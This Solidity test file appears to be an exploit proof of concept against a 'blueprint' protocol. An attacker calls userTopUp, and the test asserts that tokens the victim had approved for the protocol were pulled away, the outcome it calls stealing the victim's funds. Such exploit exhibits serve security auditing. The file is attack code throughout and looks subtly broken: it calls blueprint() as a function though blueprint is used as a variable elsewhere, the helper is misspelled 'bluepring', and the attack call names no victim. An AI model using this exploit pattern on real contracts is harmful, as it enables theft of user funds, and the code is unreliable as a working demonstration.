// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9102_L06_r1 is ExhibitHarness {
    address internal victim = address(0xBEEF);
    address internal attacker = address(0xA77AC);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint()));
        _measureToken(address(mockToken));

        // Setup: owner enables payment token and sets cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim has tokens and approves protocol (normal setup)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker also has tokens/approval so the call can execute
        mockToken.mint(attacker, 1000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 amount = 100e18;
        uint256 victimBefore = mockToken.balanceOf(victim);

        // Attacker attempts to credit self using victim's approval
        vm.prank(attacker);
        blueprint.userTopUp(address(mockToken), amount);

        // Harmful outcome: victim's tokens were pulled to fund attacker's credit
        assertLt(mockToken.balanceOf(victim), victimBefore, "victim funds not stolen");
    }

    function bluepring() internal view returns (address) {
        return address(blueprint);
    }
}
